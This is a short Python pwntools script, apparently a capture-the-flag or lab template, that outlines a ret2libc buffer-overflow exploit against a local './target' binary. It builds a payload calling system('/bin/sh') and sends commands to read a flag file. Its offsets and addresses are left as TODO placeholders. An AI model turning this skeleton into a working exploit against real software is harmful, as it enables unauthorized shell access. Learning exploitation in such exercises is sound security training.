#!/usr/bin/env python3

from pwn import *

# TODO: required amount of input to reach return address?
BUFFER_SIZE = 0x00000000


if __name__ == "__main__":
    p = process("./target")

    while True:
        line = p.readlineS().strip()
        if line == ">":
            break
        else:
            # TODO: collect info from this?
            print(line)

    # TODO: calculate addresses of system() and "/bin/sh"?
    system_addr = 0xdeadbeef
    binsh_addr = 0xdeadbeef

    payload = (b"A" * BUFFER_SIZE) + p32(system_addr) + b"BBBB" + p32(binsh_addr)

    p.sendline(payload)
    p.sendline(b"/usr/bin/id")
    p.sendline(b"/bin/cat /proc/flag")
    p.sendline(b"exit")

    p.stream()
